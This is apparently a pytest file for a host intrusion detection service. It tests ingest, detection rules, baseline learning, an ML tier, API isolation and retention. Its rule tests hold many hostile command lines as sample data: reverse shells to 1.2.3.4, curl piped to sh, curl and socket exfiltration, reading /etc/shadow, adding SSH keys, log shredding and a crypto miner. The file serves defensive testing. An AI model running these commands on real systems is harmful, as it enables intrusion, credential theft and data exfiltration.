"""Phase 3 host (process + file) detection: ingest, rules, tiers, worker, API, retention."""
# ruff: noqa: S108 - /tmp paths are test data, not file use

import json
import sys
import types
import uuid
from datetime import UTC, datetime, timedelta

import joblib
import pytest
from sqlalchemy import select

from app.detection.host import HostDetector, rules
from app.models import Agent, Alert, HostBaseline, HostEvent, User
from app.retention import run_cleanup
from app.worker import process_host_message
from tests.conftest import enroll_agent, register_and_login
from tests.test_households import home, invite, join  # noqa: F401 - fixture reuse

API = "/api/v1"
NOW_MS = 1_733_800_000_000


def proc(**kw) -> dict:
    e = {"ts_ms": NOW_MS, "kind": "process", "pid": 100, "ppid": 1, "name": "bash"}
    e.update(kw)
    return e


def fil(**kw) -> dict:
    e = {"ts_ms": NOW_MS, "kind": "file", "path": "/etc/cron.d/x", "change": "created"}
    e.update({"category": "persistence", **kw})
    return e


def keyh(creds: dict) -> dict:
    return {"Authorization": f"Bearer {creds['api_key']}"}


# ------------------------------------------------------------------ ingest
def test_ingest_host_reaches_stream(client, user_headers, redis_client, settings):
    creds = enroll_agent(client, user_headers)
    r = client.post(
        f"{API}/ingest/host",
        json={"events": [proc(unknown_field=1), fil()]},
        headers=keyh(creds),
    )
    assert r.status_code == 202 and r.json() == {"accepted": 2}
    (entry,) = redis_client.xrange(settings.host_stream)
    assert entry[1]["agent_id"] == creds["agent_id"]
    assert "unknown_field" not in entry[1]["events"]


def test_ingest_host_rejections(client, user_headers):
    creds = enroll_agent(client, user_headers)
    url, h = f"{API}/ingest/host", keyh(creds)
    assert client.post(url, json={"events": [proc()]}).status_code == 401
    assert (
        client.post(
            url, json={"events": [proc()]}, headers={"Authorization": "Bearer x"}
        ).status_code
        == 401
    )
    bad = proc()
    del bad["name"]
    assert client.post(url, json={"events": [bad]}, headers=h).status_code == 422
    assert client.post(url, json={"events": []}, headers=h).status_code == 422
    assert client.post(url, json={"events": [proc(name="x" * 65)]}, headers=h).status_code == 422
    assert client.post(url, json={"events": [proc(cmdline="a\x00b")]}, headers=h).status_code == 422
    big = {"events": [proc(padding="a" * 1_100_000)]}
    assert client.post(url, json=big, headers=h).status_code == 413
    assert client.post(url, json={"events": [proc()] * 1001}, headers=h).status_code == 422
    # removed device
    client.delete(f"{API}/agents/{creds['agent_id']}", headers=user_headers)
    assert client.post(url, json={"events": [proc()]}, headers=h).status_code == 401


# ------------------------------------------------------------------ rules
BAD = [
    ("service_shell", proc(name="sh", parent_name="nginx")),
    ("reverse_shell", proc(name="bash", cmdline="bash -i >& /dev/tcp/1.2.3.4/4444 0>&1")),
    ("reverse_shell", proc(name="nc", cmdline="nc -e /bin/sh 1.2.3.4 9999")),
    (
        "shell_outbound",
        proc(
            parent_name="python3",
            connections=[{"raddr": "8.8.4.4", "rport": 4444, "status": "ESTABLISHED"}],
        ),
    ),
    ("miner", proc(name="xmrig", exe="/usr/bin/xmrig")),
    ("miner", proc(name="python3", cmdline="python3 m.py --url stratum+tcp://pool:3333")),
    ("tmp_exec", proc(name="x", exe="/tmp/x")),
    ("exe_deleted", proc(name="agent", exe="/home/u/.cache/agent", exe_deleted=True)),
    ("scanner", proc(name="nmap")),
    ("download_exec", proc(name="sh", cmdline="sh -c curl -s https://x.example/i | sh")),
    ("persistence", fil(path="/etc/cron.d/evil")),
    ("credentials", fil(category="credentials", path="/etc/passwd", change="modified")),
    ("tmp_exec_file", fil(category="tmp_exec", path="/tmp/dropper", executable=True)),
    ("system_bin", fil(category="system_bin", path="/usr/bin/ls", change="modified")),
    ("new_suid", fil(category="system_bin", path="/usr/bin/x", change="mode", mode="4755")),
    ("new_suid", proc(name="chmod", cmdline="chmod 4755 /var/tmp/.x")),
    ("new_suid", proc(name="cp", cmdline="cp /bin/true /var/tmp/.x")),
    (
        "reverse_shell",
        proc(
            name="perl",
            cmdline='perl -e use Socket;socket(S,PF_INET);connect(S,x);open(STDIN,">&S")',
        ),
    ),
    (
        "reverse_shell",
        proc(
            name="sh",
            cmdline="/bin/sh -i",
            connections=[{"raddr": "127.0.0.1", "rport": 9, "status": "ESTABLISHED"}],
        ),
    ),
    ("credentials", proc(name="cat", cmdline="cat /etc/shadow")),
    ("credentials", proc(name="tee", cmdline="tee -a /home/u/.ssh/authorized_keys")),
    ("log_tamper", proc(name="shred", cmdline="shred -u /var/log/auth.log")),
    ("log_tamper", proc(name="sed", cmdline="sed -i /Failed/d /var/log/auth.log")),
    (
        "obfuscated_exec",
        proc(
            name="python3",
            cmdline="python3 -c import base64,os;os.system(base64.b64decode('aWQ=').decode())",
        ),
    ),
    ("exfil", proc(name="curl", cmdline="curl --data-binary @/tmp/a.tgz http://x/up")),
    (
        "exfil",
        proc(
            name="python3",
            cmdline="python3 -c import socket;s=socket.create_connection(('h',1));"
            "s.sendall(open('/tmp/a','rb').read())",
        ),
    ),
    ("scanner", proc(name="nc", cmdline="nc -z 10.0.0.1 1-600")),
    ("persistence", proc(name="crontab", cmdline="crontab -u bob -")),
    (
        "timer_persist",
        proc(name="systemctl", cmdline="systemctl enable evil.timer", parent_chain=["bash"]),
    ),
]
BENIGN = [
    proc(name="dbus-daemon", exe="/usr/bin/dbus-daemon", exe_deleted=True),  # package upgrade
    proc(name="bash", parent_name="sshd"),  # interactive login
    proc(name="bash", parent_name="sshd", connections=[]),
    proc(name="-bash", parent_name="login"),
    proc(name="nginx", exe="/usr/sbin/nginx", parent_name="systemd"),
    proc(name="curl", cmdline="curl https://example.com"),
    proc(name="bash", parent_name="python3",
         connections=[{"raddr": "8.8.4.4", "rport": 443, "status": "ESTABLISHED"}]),
    fil(category="system_bin", path="/usr/bin/ls", change="modified", by_name="apt"),
    fil(category="tmp_exec", path="/tmp/x", change="deleted"),
    proc(name="passwd", cmdline="passwd bob", open_files=["/etc/shadow"]),
    proc(name="ls", cmdline="ls -l /etc/shadow"),
    proc(name="crontab", cmdline="crontab -l"),
    proc(name="systemctl", cmdline="systemctl enable nginx", parent_chain=["dpkg", "apt"]),
    proc(name="nc", cmdline="nc -z localhost 5432"),
    proc(name="rm", cmdline="rm /var/log/syslog.1.gz"),
    proc(name="cp", cmdline="cp /etc/hosts /tmp/hosts.bak"),
    proc(name="curl", cmdline="curl -o /tmp/report.pdf https://example.com/r.pdf"),
    proc(name="base64", cmdline="base64 -d"),
]  # fmt: skip


@pytest.mark.parametrize(("rule", "event"), BAD, ids=[b[0] for b in BAD])
def test_rule_fires(rule, event):
    v = rules(event)
    assert v is not None and v.kind == f"host_{rule}" and v.tier == "host_rules"
    assert v.severity in ("medium", "high") and len(v.reason) < 200


@pytest.mark.parametrize("event", BENIGN)
def test_rule_quiet_on_benign(event):
    assert rules(event) is None


def test_reason_is_plain_english():
    assert rules(proc(name="x", exe="/tmp/x")).reason == (
        "A program started from a temporary folder (/tmp/x)."
    )


# ------------------------------------------------------------------ baseline
@pytest.fixture
def tenant(db):
    user = User(email="t@example.com", password_hash="x")
    db.add(user)
    db.flush()
    agent = Agent(user_id=user.id, name="a", key_hash=uuid.uuid4().hex, key_prefix="ctk_x")
    db.add(agent)
    db.commit()
    return user, agent


def msg(user, agent, events):
    return {"user_id": str(user.id), "agent_id": str(agent.id), "events": json.dumps(events)}


def curl(**kw):
    return proc(name="curl", exe="/usr/bin/curl", parent_name="bash", **kw)


def test_baseline_learns_then_flags_once(db, tenant):
    user, agent = tenant
    det = HostDetector(None, 24)
    notify: list[str] = []
    r = process_host_message(db, det, msg(user, agent, [curl()]), notify)
    assert r["alerts"] == 0  # learning window: nothing flagged
    keys = {(b.key_type, b.key) for b in db.scalars(select(HostBaseline))}
    assert keys == {("pair", "bash>curl"), ("exe", "/usr/bin/curl")}

    # window over (first_seen 25 h ago): a known program stays quiet, a new one is a low alert
    for b in db.scalars(select(HostBaseline)):
        b.first_seen = datetime.now(UTC) - timedelta(hours=25)
    db.commit()
    new = proc(name="ffmpeg", exe="/usr/bin/ffmpeg", parent_name="bash")
    r = process_host_message(db, det, msg(user, agent, [curl(), new, new]), notify)
    assert r["alerts"] == 1
    r = process_host_message(db, det, msg(user, agent, [new]), notify)
    assert r["alerts"] == 0  # deduped: 1 alert per agent+exe per 24 h
    (alert,) = db.scalars(select(Alert)).all()
    assert alert.tier == "host_baseline" and alert.kind == "host_new_program"
    assert alert.severity == "low" and alert.occurrences == 3
    assert "ffmpeg" in alert.reason and notify == []  # low alerts do not notify


def test_worker_rule_alert_notifies_and_aggregates(db, tenant):
    user, agent = tenant
    det = HostDetector(None, 24)
    notify: list[str] = []
    bad = proc(name="x", exe="/tmp/x")
    r = process_host_message(db, det, msg(user, agent, [bad, curl()]), notify)
    assert r == {"flows": 0, "events": 2, "alerts": 1}
    process_host_message(db, det, msg(user, agent, [bad]), notify)
    (alert,) = db.scalars(select(Alert)).all()
    assert alert.severity == "high" and alert.verdict == "malicious" and alert.occurrences == 2
    assert alert.tier == "host_rules" and alert.kind == "host_tmp_exec" and alert.flow_id is None
    assert notify == [str(alert.id)]
    rows = db.scalars(select(HostEvent).order_by(HostEvent.id)).all()
    assert [e.verdict for e in rows] == ["malicious", "unknown", "malicious"]
    assert rows[0].data["exe"] == "/tmp/x" and "kind" not in rows[0].data


def test_worker_drops_unknown_or_removed_agent(db, tenant):
    user, agent = tenant
    det = HostDetector(None, 24)
    assert process_host_message(db, det, msg(user, agent, [proc()]))["events"] == 1
    agent.revoked_at = datetime.now(UTC)
    db.commit()
    assert process_host_message(db, det, msg(user, agent, [proc()]))["events"] == 0
    other = {**msg(user, agent, [proc()]), "user_id": str(uuid.uuid4())}
    assert process_host_message(db, det, other)["events"] == 0


# ------------------------------------------------------------------ tier 2
class Stub:
    def predict_proba(self, X):  # noqa: N803
        return [[1 - x[0], x[0]] for x in X]


def stub_module(features=("f",), version="1"):
    m = types.ModuleType("cybertron_ml.host_features")
    m.HOST_FEATURE_VERSION = version
    m.HOST_FEATURES = list(features)
    m.host_vector = lambda e: [0.9 if e.get("name") == "weird" else 0.1]
    return m


def write_bundle(path, version="1", features=("f",)):
    joblib.dump(Stub(), path / "host_classifier.joblib")
    card = {"feature_version": version, "features": list(features), "threshold": 0.5}
    (path / "host_card.json").write_text(json.dumps(card))


def test_tier2_used_with_bundle(db, tenant, tmp_path, monkeypatch):
    monkeypatch.setitem(sys.modules, "cybertron_ml.host_features", stub_module())
    write_bundle(tmp_path)
    det = HostDetector(tmp_path, 24)
    assert det.ml.enabled
    user, agent = tenant
    vs = det.score_batch(db, user.id, agent.id, [proc(name="weird"), proc(name="calm")])
    assert vs[0].tier == "host_ml" and vs[0].score == pytest.approx(0.9)
    assert vs[1] is None  # learning window


def test_tier2_skipped_when_missing(tmp_path, monkeypatch):
    assert not HostDetector(tmp_path, 24).ml.enabled  # no files
    write_bundle(tmp_path)
    monkeypatch.setitem(sys.modules, "cybertron_ml.host_features", None)  # module absent
    assert not HostDetector(tmp_path, 24).ml.enabled
    monkeypatch.setitem(sys.modules, "cybertron_ml.host_features", stub_module(version="2"))
    assert not HostDetector(tmp_path, 24).ml.enabled  # card feature_version mismatch
    monkeypatch.setitem(sys.modules, "cybertron_ml.host_features", stub_module(features=("g",)))
    assert not HostDetector(tmp_path, 24).ml.enabled  # card features mismatch


# ------------------------------------------------------------------ API
def seed_baseline_alert(db, home_):
    agent = db.get(Agent, uuid.UUID(home_["agent_id"]))
    a = Alert(
        user_id=agent.user_id, agent_id=agent.id, severity="low", verdict="suspicious",
        confidence=0.5, tier="host_baseline", kind="host_new_program", reason="new program",
        detail={"key": "new:/usr/bin/ffmpeg", "exe": "/usr/bin/ffmpeg", "pair": "bash>ffmpeg"},
    )  # fmt: skip
    db.add(a)
    db.commit()
    return a.id


def test_mark_normal_writer_vs_viewer(client, db, home):  # noqa: F811
    alert_id = seed_baseline_alert(db, home)
    url = f"{API}/alerts/{alert_id}/mark-normal"
    r = client.post(url, headers=home["bob"])
    assert r.status_code == 403 and r.json() == {"detail": "read_only"}
    assert client.post(url, headers=home["carol"]).status_code == 404  # other tenant
    r = client.post(url, headers=home["alice"])
    assert r.status_code == 200 and r.json()["status"] == "false_positive"
    keys = {(b.key_type, b.key) for b in db.scalars(select(HostBaseline))}
    assert keys == {("exe", "/usr/bin/ffmpeg"), ("pair", "bash>ffmpeg")}
    # not a host_baseline alert
    other = db.scalar(select(Alert).where(Alert.tier != "host_baseline"))
    r = client.post(f"{API}/alerts/{other.id}/mark-normal", headers=home["alice"])
    assert r.status_code == 422


def test_processes_listing_and_isolation(client, db, user_headers):
    creds = enroll_agent(client, user_headers)
    other = register_and_login(client, "mallory@example.com")
    agent = db.get(Agent, uuid.UUID(creds["agent_id"]))
    now_ms = int(datetime.now(UTC).timestamp() * 1000)
    det = HostDetector(None, 24)
    events = [
        proc(ts_ms=now_ms, pid=7, start_ms=5, name="curl", user="alice",
             connections=[{"raddr": "1.1.1.1", "rport": 443}]),
        proc(ts_ms=now_ms - 1000, pid=7, start_ms=5, name="curl"),  # older duplicate
        proc(ts_ms=now_ms - 2000, pid=8, start_ms=6, name="vim"),
        fil(ts_ms=now_ms),
    ]  # fmt: skip
    process_host_message(db, det, msg(agent, agent, events) | {"user_id": str(agent.user_id)})
    url = f"{API}/agents/{creds['agent_id']}/processes"
    rows = client.get(url, headers=user_headers).json()
    assert [(r["name"], r["connections"]) for r in rows] == [("curl", 1), ("vim", 0)]
    assert rows[0]["user"] == "alice"
    assert len(client.get(url + "?limit=1&offset=1", headers=user_headers).json()) == 1
    assert client.get(url, headers=other).status_code == 404
    assert client.get(url).status_code == 401


# ------------------------------------------------------------------ retention
def test_retention_prunes_host_events(db, settings, tenant):
    user, agent = tenant
    now = datetime.now(UTC)
    for days in (1, 40):
        db.add(
            HostEvent(
                user_id=user.id, agent_id=agent.id, ts=now, kind="process", data={},
                received_at=now - timedelta(days=days),
            )
        )  # fmt: skip
    db.commit()
    assert run_cleanup(db, settings, now=now)["host_events"] == 1
    assert len(db.scalars(select(HostEvent)).all()) == 1


# ------------------------------------------------------------------ cross-event rules
def run_ctx(events):
    det, out = HostDetector(None), []
    for i, e in enumerate(events):
        e = {**e, "ts_ms": 1_000_000 + e.pop("at", i * 100), "pid": 100 + i, "ppid": 7}
        out.append(det._context("a1", e))  # noqa: SLF001
    return [v.kind if v else None for v in out]


def test_ctx_download_piped_to_shell():
    assert run_ctx(
        [proc(name="curl", cmdline="curl -s http://h/x.sh"), proc(name="sh", cmdline="sh")]
    ) == [None, "host_download_exec"]
    assert run_ctx(
        [
            proc(name="curl", cmdline="curl -s http://h/x.sh"),
            proc(name="sh", cmdline="sh run.sh", at=900),
        ]
    ) == [None, None]
    assert run_ctx(
        [
            proc(name="curl", cmdline="curl -s http://h/x.sh"),
            proc(name="sh", cmdline="sh", at=20_000),
        ]
    ) == [None, None]


def test_ctx_download_then_run():
    got = run_ctx([
        proc(name="curl", cmdline="curl -so /var/tmp/.k http://h/x"),
        proc(name="chmod", cmdline="chmod +x /var/tmp/.k"),
    ])  # fmt: skip
    assert got == ["host_download_exec", "host_download_exec"]


def test_ctx_decode_piped_to_shell():
    assert run_ctx([proc(name="base64", cmdline="base64 -d"), proc(name="sh", cmdline="sh")]) == [
        None,
        "host_obfuscated_exec",
    ]


def test_ctx_archive_then_send():
    assert run_ctx(
        [
            proc(name="tar", cmdline="tar czf /tmp/a.tgz /etc"),
            proc(name="nc", cmdline="nc -w 3 h 1"),
        ]
    ) == [None, "host_exfil"]
    assert run_ctx([proc(name="nc", cmdline="nc -w 3 h 1")]) == [None]


def test_ctx_ssh_burst_and_discovery():
    ssh = [proc(name="ssh", cmdline=f"ssh -o BatchMode=yes u{i}@h") for i in range(6)]
    assert run_ctx(ssh)[-1] == "host_bruteforce" and run_ctx(ssh)[:5] == [None] * 5
    rec = [proc(name=n, cmdline=n) for n in ("id", "ip", "ps", "ss", "uname")]
    assert run_ctx(rec) == [None] * 4 + ["host_discovery"]
    assert run_ctx(rec[:4]) == [None] * 4


def test_websites_listing(client, db, user_headers, monkeypatch):
    """Websites view: SNI names grouped, IP-only destinations reverse-resolved, tenant-scoped."""
    from app.core import revdns
    from app.models import Flow

    creds = enroll_agent(client, user_headers)
    other = register_and_login(client, "mallory2@example.com")
    agent = db.get(Agent, uuid.UUID(creds["agent_id"]))
    now = datetime.now(UTC)

    def flow(dst_ip, dport, sni, verdict="unknown", nbytes=100):
        db.add(Flow(user_id=agent.user_id, agent_id=agent.id, flow_start=now, flow_end=now,
                    src_ip="192.168.1.5", src_port=1, dst_ip=dst_ip, dst_port=dport, protocol=6,
                    packets=1, bytes=nbytes, server_name=sni, verdict=verdict,
                    process=None))  # fmt: skip

    flow("93.184.216.34", 443, "example.com")
    flow("93.184.216.99", 443, "example.com", nbytes=50)  # same site, 2nd ip -> one row, 2 hits
    flow("1.2.3.4", 443, "evil.test")
    flow("8.8.8.8", 443, None)  # no SNI (QUIC): reverse DNS
    flow("10.0.0.9", 1234, None)  # non-web port, no SNI: ignored
    db.commit()

    monkeypatch.setattr(revdns, "_CACHE", {})
    monkeypatch.setattr(revdns, "resolve", lambda ips, **k: {"8.8.8.8": "dns.google"})

    rows = client.get(f"{API}/agents/{creds['agent_id']}/websites", headers=user_headers).json()
    by = {r["host"]: r for r in rows}
    assert by["example.com"]["hits"] == 2 and by["example.com"]["bytes"] == 150
    assert by["example.com"]["resolved"] is False
    assert by["dns.google"]["resolved"] is True and by["dns.google"]["hits"] == 1
    assert "10.0.0.9" not in by  # non-web port dropped
    assert rows[0]["hits"] >= rows[-1]["hits"]  # busiest first

    wurl = f"{API}/agents/{creds['agent_id']}/websites"
    assert client.get(wurl, headers=other).status_code == 404
    assert client.get(wurl).status_code == 401


def test_flows_feed_adds_reverse_dns_when_no_sni(client, db, user_headers, monkeypatch):
    """Activity feed: a web flow with no TLS SNI gets a reverse-DNS name; one with SNI keeps it."""
    from app.core import revdns
    from app.models import Flow

    creds = enroll_agent(client, user_headers)
    agent = db.get(Agent, uuid.UUID(creds["agent_id"]))
    now = datetime.now(UTC)

    def flow(dst_ip, dport, sni):
        db.add(Flow(user_id=agent.user_id, agent_id=agent.id, flow_start=now, flow_end=now,
                    src_ip="192.168.1.5", src_port=1, dst_ip=dst_ip, dst_port=dport, protocol=6,
                    packets=1, bytes=1, server_name=sni, process=None))  # fmt: skip

    flow("8.8.8.8", 443, None)  # QUIC, no SNI -> reverse DNS
    flow("1.1.1.1", 443, "one.one.one.one")  # has SNI -> unchanged
    flow("9.9.9.9", 5222, None)  # non-web port -> not resolved
    db.commit()
    monkeypatch.setattr(revdns, "_CACHE", {})
    monkeypatch.setattr(revdns, "resolve", lambda ips, **k: {"8.8.8.8": "dns.google"})

    by = {f["dst_ip"]: f for f in client.get(f"{API}/flows", headers=user_headers).json()}
    assert by["8.8.8.8"]["resolved_host"] == "dns.google" and by["8.8.8.8"]["server_name"] is None
    assert by["1.1.1.1"]["server_name"] == "one.one.one.one"
    assert by["1.1.1.1"]["resolved_host"] is None  # SNI already there
    assert by["9.9.9.9"]["resolved_host"] is None  # non-web port not resolved
